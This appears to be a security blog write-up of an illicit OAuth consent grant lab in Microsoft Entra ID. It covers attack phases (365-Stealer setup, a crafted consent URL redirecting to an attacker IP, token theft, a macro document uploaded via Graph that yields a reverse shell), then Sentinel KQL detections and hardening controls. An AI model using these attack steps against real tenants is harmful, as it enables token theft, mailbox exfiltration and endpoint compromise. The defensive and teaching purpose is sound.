---
title: "Illicit Consent Grant in Microsoft Entra ID: Attack, Detection, and Defence"
date: 2026-06-28
author: Syed Muhammad Saqlain (dx73r)
tags: [cloud-security, azure, entra-id, m365, oauth, phishing, mitre-attack, microsoft-sentinel, lab-writeup, portfolio]
---

<p align="center">
  <img src="screenshots/illicit_attack.jpg" alt="Illicit consent grant hero" width="820">
</p>


## Introduction

Most people picture an Azure compromise as something exotic. A leaked storage key, an open container, a misconfigured firewall rule. The reality is far less interesting. The easiest way into a modern Microsoft 365 tenant is to let the user hand you a valid OAuth token, by tricking them into consenting to a malicious application.

This is the **Illicit Consent Grant Attack**, mapped to MITRE ATT&CK [T1528: Steal Application Access Token](https://attack.mitre.org/techniques/T1528/). It does not need a vulnerability, a CVE, or a credential. It abuses Entra ID exactly the way the OAuth specification was designed to work, which is what makes it both effective for attackers and overlooked by defenders.

This post is the writeup of my AzureConsentLab project. It covers what the attack is, why it works, where it has appeared in the wild, how I reproduced it end to end in Altered Security's CARTP lab, the Microsoft Sentinel detections I built on top of it, and the prevention controls that shut the technique down at the consent screen. The companion repo on GitHub holds the KQL for the detections alongside this writeup.

---

## 1. Why OAuth Consent Matters

Before the attack makes sense, the legitimate flow needs to.

In Microsoft 365 and Entra ID, a third party application can request **delegated permissions** to a user's data. Examples include a calendar app asking to read your calendar, a productivity tool asking to read your mailbox, a backup utility asking to read your files. The mechanism is OAuth 2.0 with OpenID Connect on top.

The flow looks like this. The application redirects the user to `login.microsoftonline.com` with a list of requested scopes. The user authenticates against Entra ID (their password, their MFA, their Conditional Access policies). Entra ID then displays a consent screen that lists the application name, the publisher, and the permissions requested. The user clicks **Accept**. Entra ID returns an authorisation code to the application's registered redirect URI. The application exchanges that code for an **access token** (short lived, currently around one hour) and, if the `offline_access` scope was requested, a **refresh token** (typically valid for ninety days). The application now calls Microsoft Graph as the user, with the user's effective access, for the lifetime of those tokens.

Two things are worth pausing on.

First, the user's password never leaves Microsoft. The application never sees it. This is good design. It is also what makes the attack work, because the attacker does not need to phish a credential, defeat MFA, or break Conditional Access. The user authenticates against the real Microsoft, and Microsoft signs the token.

Second, delegated permissions inherit the user's access. If the consenting user is a global administrator, the granted application can act with global administrator authority. If the user can read every file in the SharePoint tenant, so can the app once `Files.Read.All` is consented. The trust boundary is the consent screen, and once the user clicks Accept there is no further check at the data plane.

That is the design. The attack inverts it.

---

## 2. What is the Illicit Consent Grant Attack

The attacker registers their own application in their own Entra ID tenant, configures it as multi tenant so that users from any organisation can consent, dresses it up with a name and a redirect URI of their choosing, and sends victims a crafted Microsoft consent link.

The victim sees a real `login.microsoftonline.com` page. The certificate is valid. MFA prompts as normal. The consent dialog is the genuine Microsoft one. Every URL bar trick a security aware user has been trained to look for passes. They click Accept. The attacker receives an authorisation code, exchanges it for an access token and a refresh token, and walks away with delegated access to the user's mailbox, files, or whatever scopes were requested. The user's password was never touched. The Sign in logs in the victim's tenant look ordinary, because, technically, the user did sign in. They signed in to their own tenant. They just consented to the wrong application while doing it.

The variant most people in the industry call **consent phishing** is the consumer facing version of this technique. The variant tracked under T1528 is the same primitive used by sophisticated threat actors for persistence and data theft against enterprise targets.

What sets the technique apart from credential phishing:

| Property | Credential Phishing | Illicit Consent Grant |
|---|---|---|
| Password captured | Yes | No |
| MFA bypassed | Only with AiTM | Yes, natively |
| Survives password reset | No | Yes (until token revoked) |
| Visible in Sign in logs | Yes, as an anomalous sign in | No, looks like a normal sign in |
| Detection surface | Sign in logs, MFA logs, EDR | Audit logs (`Consent to application`), Graph telemetry |
| Defender muscle memory | Strong | Weak |

That last row is the operational story. Defenders have spent fifteen years building credential phishing playbooks. The OAuth surface is comparatively under instrumented in most tenants.

---

## 3. A Short History of Consent Abuse

The technique is not new, but the volume and sophistication have risen sharply over the last five years.

The first widespread public coverage came with the **PerSwaysion** campaign in 2020, where attackers abused Microsoft Sway and consent flows to harvest tokens from professional services firms. Microsoft published its first major piece of public guidance on consent phishing the same year.

In 2022, Microsoft and Proofpoint both reported on a campaign in which attackers abused **verified publisher** status to make their consent prompts look more trustworthy. Verified publisher is the Microsoft Partner Network blue tick that is supposed to give users confidence that an app comes from a legitimate vendor. Threat actors obtained verified status through compromised or fraudulent partner accounts and used it to harvest mailbox access from organisations across the United Kingdom and Ireland.

In January 2024 Microsoft attributed its own corporate email compromise to **Midnight Blizzard** (also tracked as APT29 and NOBELIUM). The attack chain started with password spray against a legacy non production tenant, but the persistence mechanism was the creation of a malicious OAuth application that granted `full_access_as_app` to Exchange Online. Once that consent was in place, password resets did not help. The attacker had a token that did not depend on user authentication at all.

More recently Microsoft Threat Intelligence has been tracking **Storm-2372**, who use the related device code phishing flow against government and NGO targets. Device code phishing is not technically the same as illicit consent (it abuses a different OAuth flow designed for input constrained devices) but it sits in the same family. The lesson is the same. The OAuth authorisation surface is wide. Defenders who only watch sign ins are missing most of it.

The cost asymmetry is the thing to take away from the history. A successful consent grant gives ninety days of access that survives password resets and is invisible to anyone looking at Sign in logs alone. The cost of getting the defence right is one toggle in the portal, an admin consent workflow, a handful of Conditional Access rules, and a Sentinel query. The gap is operational, not technical.

---

## 4. The CARTP Lab Walkthrough

The next sections walk through Learning Objective 9 from Altered Security's *Attacking and Defending Azure AD* (CARTP). Running the attack hands on was what made the rest of this project worth writing, because describing the kill chain in the abstract is not the same as having watched the redirect happen and inspected the resulting token.

### Lab environment

| Component | Detail |
|---|---|
| Lab platform | Altered Security, *Attacking and Defending Azure AD* (AzAD) |
| Learning objective | LO 9, Illicit Consent Grant Attack |
| Attacker tooling | [365-Stealer](https://github.com/AlteredSecurity/365-Stealer) by AlteredSecurity, XAMPP, Python 3 |
| Attacker host | `172.16.150.93` (isolated lab network) |
| Victim tenant | `defcorphq.onmicrosoft.com` |
| Victim user | `MarkDWalden@defcorphq.onmicrosoft.com` |
| Attacker tenant | Separate lab tenant from the victim |

> **Ethics note.** Everything below was performed inside an isolated training tenant explicitly provisioned for this exercise. The same actions against an organisation you do not own would be unauthorised access under the UK Computer Misuse Act 1990 and equivalent legislation elsewhere. This writeup exists to make the technique easier to detect and to harden against, not to encourage anyone to point it at a live tenant.

### High level kill chain

```
[Attacker Tenant]                                    [Victim Tenant]
─────────────────                                    ────────────────
 1. Register multi tenant app
 2. Add delegated Graph permissions
 3. Generate client secret
 4. Stand up 365-Stealer on XAMPP
                                                     5. Victim opens link
                                                     6. Victim consents
 7. 365-Stealer receives auth code  ◄──── redirect ──┘
 8. Exchange code for access and refresh tokens
 9. Use Graph API as the victim
10. Upload malicious .doc to victim's OneDrive
11. Wait for victim execution, get shell
```

---

## 5. Phase 1: The Attacker App Registration

The first move is an entirely normal Entra ID **App registration** in the attacker's own tenant. Nothing about this step is malicious in isolation. It is the same wizard a legitimate developer would use to publish a productivity tool.

<!-- SCREENSHOT: Entra portal > App registrations. Two panels: opening the wizard, and the resulting student93 app. -->
<p align="center">
  <img src="screenshots/app_reg_1.png" alt="Opening App registration from the tenant overview" width="48%">
  &nbsp;
  <img src="screenshots/app_reg_2.png" alt="student93 app visible in the App registrations list" width="48%">
  <br>
  <em>Figure 5.1: Registering the attacker's multi-tenant application inside their own tenant.</em>
</p>

| Setting | Value |
|---|---|
| App Name | `student93` |
| Application (Client) ID | `b2637823-e604-4929-bea4-2d6cea4d6d42` |
| Directory (Tenant) ID | `e2277a76-28d6-4f61-8642-8852fddc1642` |
| Supported account types | Multiple organisations, multiple Entra ID tenants |
| Redirect URI | `https://172.16.150.93/login/authorized` |
| Client Secret | (REDACTED) |


Two settings make this dangerous.

**Multi tenant** is what allows users from outside the attacker's own tenant, including the victim, to consent to the application. A single tenant app would be limited to the attacker's own employees and would not work for this campaign.

The **redirect URI** points at attacker controlled infrastructure where the OAuth authorisation code will land. Entra ID will only redirect to a URI registered against the application, so the attacker needs to control that endpoint and have it ready before the campaign starts.

### Requested permissions

Delegated, low friction permissions are chosen deliberately at this stage. The aim is to avoid triggering admin consent and to make the prompt look unremarkable to the user.

| Scope | Type | Why the attacker chose it |
|---|---|---|
| `User.Read` | Delegated | Default for almost every legitimate app, never raises eyebrows |
| `User.ReadBasic.All` | Delegated | Reasonable for any directory or contact application |

<!-- SCREENSHOT: API permissions blade for student93 showing the two delegated Graph scopes used in the initial consent request highlighted. -->
<p align="center">
  <img src="screenshots/attacker_api_perms.png"
       alt="student93 API permissions in the Entra portal with User.Read and User.ReadBasic.All highlighted"
       width="820">
  <br>
  <em>Figure 5.2: Configured Microsoft Graph permissions on <code>student93</code>. The initial consent campaign only requests <code>User.Read</code> and <code>User.ReadBasic.All</code> (highlighted) to keep the prompt low-friction; the richer scopes are staged for follow-on consent requests after the victim has already trusted the app.</em>
</p>


These two scopes are user consentable in most default tenant configurations. The principle that matters here is **delegated**. The application will act as the user with the user's effective access. In a real campaign, the attacker adds richer scopes (`Mail.Read`, `Files.ReadWrite.All`, `offline_access`) after the initial consent in a separate request, by which time the victim has already trusted the brand.

---

## 6. Phase 2: Standing Up 365-Stealer

[365-Stealer](https://github.com/AlteredSecurity/365-Stealer) is a PHP and Python tool from AlteredSecurity that handles the OAuth dance, the token exchange, and the post consent exploitation. It runs on XAMPP and exposes the malicious redirect endpoint that the application is registered against.

XAMPP is started first so that Apache serves the redirect URI over HTTPS on the attacker host.

<p align="center">
  <img src="screenshots/xampp_config.png"
       alt="XAMPP Control Panel with Apache configured to serve on ports 82 and 8443"
       width="760">
  <br>
  <em>Figure 6.1: XAMPP Apache configured to serve the malicious redirect URI. Ports 82 and 8443 are used to avoid clashing with anything else already bound to 80/443 on the attacker host.</em>
</p>

With the server up, the configuration pushed into 365-Stealer mirrors the app registration:

```
Client ID                   : b2637823-e604-4929-bea4-2d6cea4d6d42
Client Secret               : (REDACTED)
Redirect URL                : https://172.16.150.93/login/authorized
Redirect URL After Stealing : https://www.office.com
Macros File Path (.vbs/.ps1): (none, press Enter)
OneDrive Extensions         : (default, press Enter)
Delay                       : 1
```

<!-- SCREENSHOT: 365-Stealer's `--set-config` run on the attacker host, showing the successful config apply. Client Secret redacted. -->
<p align="center">
  <img src="screenshots/m365_stealer_config.png"
       alt="365-Stealer configuration applied via PowerShell, showing Client ID, Redirect URL, and success confirmation"
       width="760">
  <br>
  <em>Figure 6.2: 365-Stealer configured with the attacker application's client ID, secret, and redirect URI. The tool is now ready to catch the authorisation code that the victim's browser will hand it after consent.</em>
</p>

The **Redirect URL After Stealing** is the social engineering polish. After the victim consents, their browser is bounced to the real `office.com`. Nothing in the victim's experience feels off. They went to a Microsoft sign in page, signed in, clicked Accept on a consent prompt, and ended up on Office. That is exactly what happens when they consent to a legitimate app, so the lack of friction is the point.

---

## 7. Phase 3: Delivery and Consent

365-Stealer generates a crafted consent URL of the form:

```
https://login.microsoftonline.com/common/oauth2/v2.0/authorize
  ?client_id=b2637823-e604-4929-bea4-2d6cea4d6d42
  &response_type=code
  &redirect_uri=https%3A%2F%2F172.16.150.93%2Flogin%2Fauthorized
  &response_mode=query
  &scope=User.Read%20User.ReadBasic.All%20offline_access
  &state=<random>
```

The scope parameter above is the low-friction two-scope form used for the initial consent. Once the victim has consented once, the attacker returns to the app registration, adds richer scopes (`Mail.Read`, `Files.ReadWrite.All`, `offline_access`), and generates a second link that uses `scope=https://graph.microsoft.com/.default+openid+offline_access`. The `.default` value pulls every permission currently configured on the app in a single consent, and that is the form of the URL visible in Figure 7.1.

The crucial thing to notice is the host. The user authenticates against the genuine `login.microsoftonline.com`. There is no fake login page involved. The consent dialog they see is the real one, served by Microsoft, signed by Microsoft. The TLS certificate is valid. The URL bar looks exactly as it should. Every signal a security aware user has been told to check passes cleanly.

In the lab the victim (`MarkDWalden@defcorphq.onmicrosoft.com`) opens the link, signs in with their real credentials, sees the consent prompt, and clicks Accept.

<!-- SCREENSHOT: 365-Stealer terminal, full picture of the receiving side. Phishing link the attacker generated, incoming GET carrying the authorization code from the victim, and the automatic post-token enumeration and mailbox drain that follow. -->
<p align="center">
  <img src="screenshots/stealer_callback.png"
       alt="365-Stealer terminal showing the phishing link, incoming authorization code from the victim, and post-consent mailbox drain"
       width="900">
  <br>
  <em>Figure 7.1: The attacker-side view of the whole consent-to-exfiltration window. The red-boxed <code>Phishing Link =&gt;</code> line is the crafted URL sent to the victim. The <code>GET /login/authorized?code=...</code> line is the victim's browser returning the authorization code the instant they click Accept. Everything in the second red box (tenant enumeration, licence check, Outlook folder creation, and the wall of "Email saved successfully" lines) happens automatically within seconds of the code arriving, using the access and refresh tokens 365-Stealer mints from it. The victim sees none of this; their browser lands on <code>office.com</code>.</em>
</p>

The consent prompt itself is not screenshotted here because I was the operator in this exercise, not the target; the victim persona is played by Altered Security's lab automation, and its browser is not accessible to the student. What the attacker sees on the receiving end is Figure 7.1.

What the user actually consented to, with the visible scope list, is:

> *This app would like to: sign you in and read your profile, read all users' basic profiles.*

That is a reasonable looking prompt for almost any internal productivity tool. Most users will not pause on it.

---

## 8. Phase 4: Token Theft and Graph API Access

Entra ID redirects the victim's browser back to the attacker:

```
https://172.16.150.93/login/authorized?code=<auth_code>&state=<state>
```

365-Stealer takes the authorisation code, posts to `/oauth2/v2.0/token` along with the client secret, and receives an **access token** and a **refresh token** in response. The access token is good for around one hour. The refresh token is good for up to ninety days and is the prize, because it lets the attacker mint new access tokens for the whole period without needing the user to do anything ever again.

With the access token in hand, 365-Stealer enumerates the victim's account via Microsoft Graph. Profile data, basic directory information, anything the granted scopes allow. None of this requires the victim's password. None of it triggers another sign in event from the victim's device.

<!-- SCREENSHOT: 365-Stealer web UI on the attacker host (https://172.16.150.93 in the lab), showing the captured victim row with access token, refresh token, and granted scopes. Black out the actual token values before publishing. -->
<p align="center">
  <img src="screenshots/stealer_token_dashboard.png"
       alt="365-Stealer dashboard showing the victim's captured access token, refresh token, and granted scopes"
       width="880">
  <br>
  <em>Figure 8.1: 365-Stealer's dashboard after the consent. The victim row shows the minted access token, the 90-day refresh token, and the scopes those tokens carry. From this point the attacker no longer needs the victim's browser at all; every subsequent Graph call is signed by the refresh token, invisible to the victim's Sign-in logs.</em>
</p>

At this point the attack is, by any reasonable definition, complete. The attacker has persistent delegated access to the victim's identity. Everything that follows is what they choose to do with it.

---

## 9. Phase 5: Weaponising OneDrive Access

The next step is to plant a malicious document in the victim's OneDrive using the captured refresh token. The document is built first, then uploaded through Graph.

The document itself is generated using the Nishang `Out-Word.ps1` helper. `Out-Word` wraps a caller-supplied PowerShell payload into a macro-enabled Word file that runs the payload on open. The helper is staged on the attacker's own XAMPP server so that it can be pulled into memory on a controlled endpoint without touching disk, and called with a reverse-shell payload that will call back to the attacker's C2 listener when the macro fires.

<!-- SCREENSHOT: Two-panel figure. Top: Out-Word.ps1 hosted on the attacker's XAMPP server. Bottom: PowerShell terminal pulling Out-Word.ps1 into memory via iex and generating student93.doc with an embedded reverse-shell payload. -->
<p align="center">
  <img src="screenshots/mal_doc_creation.png"
       alt="Out-Word.ps1 hosted on the attacker's XAMPP server at 172.16.150.93 port 82"
       width="820">
  <br>
  <img src="screenshots/pwsh_mal_doc.png"
       alt="PowerShell session using Out-Word to generate student93.doc with an embedded reverse-shell payload"
       width="820">
  <br>
  <em>Figure 9.1: Staging and generating the OneDrive payload. Top: the Nishang <code>Out-Word.ps1</code> helper served from the attacker's XAMPP host at <code>172.16.150.93:82</code>. Bottom: from a PSSession on a controlled office VM, the attacker disables Defender real-time monitoring, pulls <code>Out-Word.ps1</code> into memory via <code>iex</code>, and calls it with a reverse-shell payload aimed at the C2 listener on port 4444, producing <code>student93.doc</code>.</em>
</p>

With `student93.doc` in place, 365-Stealer uploads it to the victim's OneDrive over Graph using the refresh token. A C2 listener is started first to catch the eventual callback.

```powershell
cd C:\xampp\htdocs\365-Stealer
python 365-Stealer.py `
  --refresh-user MarkDWalden@defcorphq.onmicrosoft.com `
  --upload C:\AzAD\Tools\student93.doc
```

The macro laden document lands in the victim's own OneDrive. When the victim, or a colleague they share the file with, opens it from what looks like a trusted source, the macro fires and a reverse shell connects back to the listener.

<!-- SCREENSHOT: netcat listener on the attacker's host catching the reverse shell from DEFENG-CONSENT after the macro fires on document open. -->
<p align="center">
  <img src="screenshots/shell_callback.png"
       alt="Netcat listener on port 4444 receiving a reverse shell from DEFENG-CONSENT as Administrator"
       width="720">
  <br>
  <em>Figure 9.2: Reverse shell landing on the attacker's netcat listener. The connection is from <code>172.16.1.11</code> (the DEFENG-CONSENT endpoint where Mark opened <code>student93.doc</code>), and the shell context is <code>defeng-consent\Administrator</code>. From here every subsequent action, cached Azure context, tokens on disk, local privilege escalation, is on-endpoint and no longer requires the OAuth consent path.</em>
</p>

Why this works so well in practice:

1. Files arriving via OneDrive bypass the email gateway's attachment scanning, because they never travelled through email.
2. The document is stored in the victim's own tenant, so it inherits the trust that internal storage usually has.
3. Subsequent lateral movement, through shares, Teams messages, or co authored documents, looks like ordinary collaboration to a SOC.

This phase is the part the lab uses to make a point about post consent impact, but in a real campaign the more common objective is outright data theft from the mailbox or from OneDrive. The attacker reads what they want, the user notices nothing, and the refresh token keeps issuing access tokens for three months.

---

## 10. Detection: What a SOC Should Be Looking For

The attack walkthrough is interesting, but it is not the point of this project. The detection work is.

Five Microsoft Sentinel analytics rules and four hunting queries cover the practical surface for catching this technique end to end, from the initial consent event through post-consent Graph abuse. The full catalogue with data sources, tuning guidance, and rule-to-MITRE mapping lives in [`detections/analytics-rules.md`](detections/analytics-rules.md), and the ad hoc hunts in [`detections/hunting-queries.md`](detections/hunting-queries.md). Every rule maps to MITRE ATT&CK T1528; the mass-mailbox rule also maps to T1114.002, and the admin consent rule to T1098.003.

The three subsections below walk through the primary signals in prose. The shipped rules expand on each with entity mappings, verified-publisher allowlists, first-party exclusions, and per-rule tuning notes.

### 10.1 New consent grant to high risk delegated scopes

This is the primary signal. Anyone consenting an application to `Mail.Read`, `Mail.ReadWrite`, `Files.Read.All`, `Files.ReadWrite.All`, `Directory.Read.All`, or `offline_access` is the event a defender actually wants to see. In a healthy tenant this event is rare, and is almost always known in advance.

```kql
let high_risk_scopes = dynamic([
    "Mail.Read", "Mail.ReadWrite", "Mail.Send",
    "Files.Read.All", "Files.ReadWrite.All",
    "Directory.Read.All", "Directory.ReadWrite.All",
    "offline_access"
]);
AuditLogs
| where OperationName in ("Consent to application", "Add delegated permission grant")
| extend ConsentedBy = tostring(InitiatedBy.user.userPrincipalName)
| extend AppDisplayName = tostring(TargetResources[0].displayName)
| extend AppId = tostring(TargetResources[0].id)
| mv-expand ModifiedProperty = TargetResources[0].modifiedProperties
| extend ScopeBlob = tostring(ModifiedProperty.newValue)
| where ScopeBlob has_any (high_risk_scopes)
| project TimeGenerated, ConsentedBy, AppDisplayName, AppId, ScopeBlob, CorrelationId
```

I would run this as a near real time analytic with a single event threshold. The false positive rate in a tenant of any size is low enough that an analyst can triage every hit. Tuning is mostly about adding known good application IDs to an exclusion list rather than raising the bar.

### 10.2 Consent to an application with an unusual reply URL

Verified publisher abuse is real, so I do not rely on publisher status alone. What I do look for is a reply URL that does not match a known good domain pattern. Anything pointing at a raw IP address (as in the CARTP lab), a free hosting domain, or a TLD the organisation does not normally see is worth a closer look.

```kql
let known_good_domains = dynamic([
    "microsoft.com", "office.com", "azurewebsites.net",
    "<your-corporate-domain>.com"
]);
AuditLogs
| where OperationName == "Add service principal"
| extend AppDisplayName = tostring(TargetResources[0].displayName)
| mv-expand prop = TargetResources[0].modifiedProperties
| where tostring(prop.displayName) == "ReplyUrls"
| extend ReplyUrls = tostring(prop.newValue)
| extend UnusualReply = not(ReplyUrls has_any (known_good_domains))
| where UnusualReply
| project TimeGenerated, AppDisplayName, ReplyUrls
```

This query is noisier. I run it as a Hunting query rather than a fire and forget rule. It is the kind of thing an analyst pivots into after the rule in section 10.1 fires, to add context. In the CARTP scenario this query would flag `https://172.16.150.93/login/authorized` immediately, because the reply URL is a raw private IP.

### 10.3 Post consent Graph activity from a newly consented service principal

This is the detection that survives evasion. Even if an attacker registers an application with a benign looking name, a verified publisher account, and an innocuous reply URL pointing at a respectable looking domain, they still have to call Microsoft Graph eventually. That is the whole point of the technique. The signal to watch for is a service principal that was consented within the last twenty four hours and is now reading mail or files at meaningful volume.

```kql
let recent_consents =
    AuditLogs
    | where TimeGenerated > ago(24h)
    | where OperationName in ("Consent to application", "Add delegated permission grant")
    | extend AppId = tostring(TargetResources[0].id)
    | distinct AppId;
AADServicePrincipalSignInLogs
| where TimeGenerated > ago(24h)
| where AppId in (recent_consents)
| summarize Calls = count(),
            DistinctResources = dcount(ResourceDisplayName)
        by AppId, AppDisplayName, bin(TimeGenerated, 1h)
| where Calls > 50 or DistinctResources > 3
```

The thresholds are deliberately conservative and need to be tuned per tenant. In a small tenant fifty Graph calls in an hour from a one day old service principal is a clear signal. In a larger tenant the same query keyed on `dcount(ResourceDisplayName)` instead of raw call count tends to surface the interesting cases without drowning the analyst.

### 10.4 Beyond Sentinel: Defender for Cloud Apps

Microsoft Defender for Cloud Apps ships an **OAuth apps** view and a related policy engine that catches a lot of the same ground without writing KQL. Out of the box it scores apps on permission level, publisher reputation, and community use, and the built in *App governance* add on (where licensed) ships pre built policies for high risk consent activity and sudden spikes in newly consented apps across multiple users (the campaign indicator that is hard to catch any other way).

If the tenant has the licence, turning App governance on and configuring the policies is the highest leverage detection work available, full stop. It does in a few clicks what writing the queries above does in code.

---

## 11. Prevention and Hardening

Detection without hardening is a treadmill. This section is the controls I would recommend during an advisory engagement, each mapped to a **Microsoft Cloud Security Benchmark** (MCBS) control so that the recommendations land in language a GRC team already speaks. Applied together, they shift the attack from "one careless click and the tokens are minted" to "one careless click and a reviewer sees a request before anything is granted".

### 11.1 Disable end user consent for unverified applications

The single highest impact change in this whole project. Under **Entra ID, Enterprise applications, Consent and permissions**, set user consent to *Allow user consent for apps from verified publishers, for selected permissions*. In higher assurance environments, disable user consent entirely.

This control alone would have stopped the CARTP lab attack at step five. The `student93` application has no verified publisher, so the consent prompt would refuse to display and the user would have nothing to click.

Maps to MCBS **IM-3** (Manage application identities securely and automatically) and to CIS Microsoft Azure Foundations Benchmark control **1.15**.

### 11.2 Enable the admin consent workflow

Once user consent is restricted, legitimate apps still need a path to approval. The **admin consent workflow** replaces the *Accept* button with a *Request approval* button, routes the request to a configured reviewer (usually a privileged role or a security mailbox), and creates an auditable record. The reviewer sees who asked for what and which scopes were requested before anything is granted.

This is the control that lets the previous one survive contact with users. Without it, security gets blamed for breaking workflows. With it, the conversation shifts to which apps the business actually needs.

Maps to MCBS **PA-1** (Separate and limit highly privileged or administrative users).

### 11.3 Conditional Access application filters

Conditional Access policies can target service principals as well as users. A policy that blocks sign ins from any application not on an allow list of approved enterprise apps is a strong backstop, and the *filter for applications* condition makes that practical to maintain at scale rather than by listing app IDs one at a time.

This is the layer that catches the residual case where a verified publisher application slips through the consent controls but still should not be running in the tenant.

Maps to MCBS **IM-1** (Use centralised identity and authentication system).

### 11.4 App governance in Defender for Cloud Apps

Already covered as a detection control in section 10.4. From a prevention perspective, App governance can also be configured to automatically disable apps that breach its policies, which closes the loop on a freshly consented malicious app before the attacker has time to use the refresh token.

Maps to MCBS **LT-1** (Enable threat detection capabilities) and **IR-3** (Detection and analysis, investigate an incident).

### 11.5 Service principal lifecycle review

The boring control that catches the long tail. A quarterly review of consented applications, with anything stale or low usage being decommissioned, is the operational habit that closes the door on apps that consented six months ago and are now forgotten about. Most tenants accumulate a long tail of service principals that are nobody's job to look at. Make it somebody's job.

Maps to MCBS **IM-3** (Manage application identities) and **PA-3** (Manage lifecycle of identities and entitlements).

### 11.6 User awareness, evolved

Traditional phishing training tells users to check the URL. That advice does not help here. The consent screen *is* a real Microsoft screen. The URL bar *is* `login.microsoftonline.com`. The lesson has to change.

The thing for users to read is the application name, the publisher, and the requested permissions. The instinct to develop is to treat an unexpected consent prompt the same way they would treat an unexpected MFA prompt. If you did not initiate it, do not approve it.

This is not a technical control, but training material is part of the project repo because the technical controls alone cannot cover every case.

---

## 12. What I Took Away From Building This

Five things stand out from working this end to end, and I want to be honest about them.

1. **The perimeter is identity.** Network controls do not help here. The whole kill chain happens between the user's browser and Microsoft. A traditional NDR or EDR stack sees nothing useful.
2. **OAuth is a delegation system, not an authentication system.** Treat every consent grant as a privilege grant, and govern it the same way you would govern a role assignment.
3. **Multi tenant app registrations are part of your attack surface even if you do not have any.** Your users can consent to apps from any other tenant unless you actively disable that. The default is open. That is the single decision that creates most of the risk this project addresses.
4. **Detection requires you to instrument the audit log.** The events you need are there. `Consent to application` carries the consenting user, the application ID, the scopes, and the correlation ID. Most tenants are not querying it. Writing the KQL was the easy part. Deciding the thresholds and writing rule descriptions that an on call analyst can action at three in the morning was the harder part.
5. **The fix is mostly configuration.** Restricting user consent is one toggle. Enabling the admin consent workflow is another. Most tenants leave both at the wrong default. Closing the gap is a five minute job in the portal that displaces a thirty page detection engineering effort.

The other thing I learned, which surprised me a little, is that writing the README took longer than writing the queries. That is the right ratio for a portfolio project. A detection nobody reads catches nothing.

---

## 13. References

- MITRE ATT&CK, [T1528: Steal Application Access Token](https://attack.mitre.org/techniques/T1528/).
- Microsoft Threat Intelligence, [Midnight Blizzard: Guidance for responders on nation state attack](https://www.microsoft.com/en-us/security/blog/2024/01/25/midnight-blizzard-guidance-for-responders-on-nation-state-attack/) (January 2024).
- Microsoft Security Blog, [Protecting your remote workforce from application based attacks like consent phishing](https://www.microsoft.com/en-us/security/blog/2020/07/08/protecting-remote-workforce-application-attacks-consent-phishing/) (July 2020).
- Microsoft Learn, [Detect and remediate illicit consent grants](https://learn.microsoft.com/en-us/defender-office-365/detect-and-remediate-illicit-consent-grants).
- Microsoft Learn, [Configure user consent settings](https://learn.microsoft.com/en-us/entra/identity/enterprise-apps/configure-user-consent).
- Microsoft Learn, [Configure the admin consent workflow](https://learn.microsoft.com/en-us/entra/identity/enterprise-apps/configure-admin-consent-workflow).
- Microsoft Learn, [App governance in Microsoft Defender for Cloud Apps](https://learn.microsoft.com/en-us/defender-cloud-apps/app-governance-manage-app-governance).
- Microsoft Learn, [Investigate and remediate risky OAuth apps](https://learn.microsoft.com/en-us/defender-cloud-apps/investigate-risky-oauth).
- Microsoft Cloud Security Benchmark v1, controls **IM-1**, **IM-3**, **PA-1**, **PA-3**, **LT-1**, **IR-3**.
- CIS Microsoft Azure Foundations Benchmark, control **1.15** (user consent for applications).
- Altered Security, [Attacking and Defending Azure AD (CARTP)](https://www.alteredsecurity.com/azureadlab), Learning Objective 9.
- AlteredSecurity, [365-Stealer on GitHub](https://github.com/AlteredSecurity/365-Stealer).

---

*Project repo: [github.com/dx73r/AzureConsentLab](https://github.com/dx73r/AzureConsentLab). I write up Azure and Entra ID security work at [dx73r.me](https://dx73r.me).*

##### A supporter is worth a thousand followers. [Buy Me a Coffee](https://www.buymeacoffee.com/dx73r). If you like this writeup, follow me on [GitHub](https://github.com/dx73r) and [LinkedIn](https://www.linkedin.com/in/dx73r/).
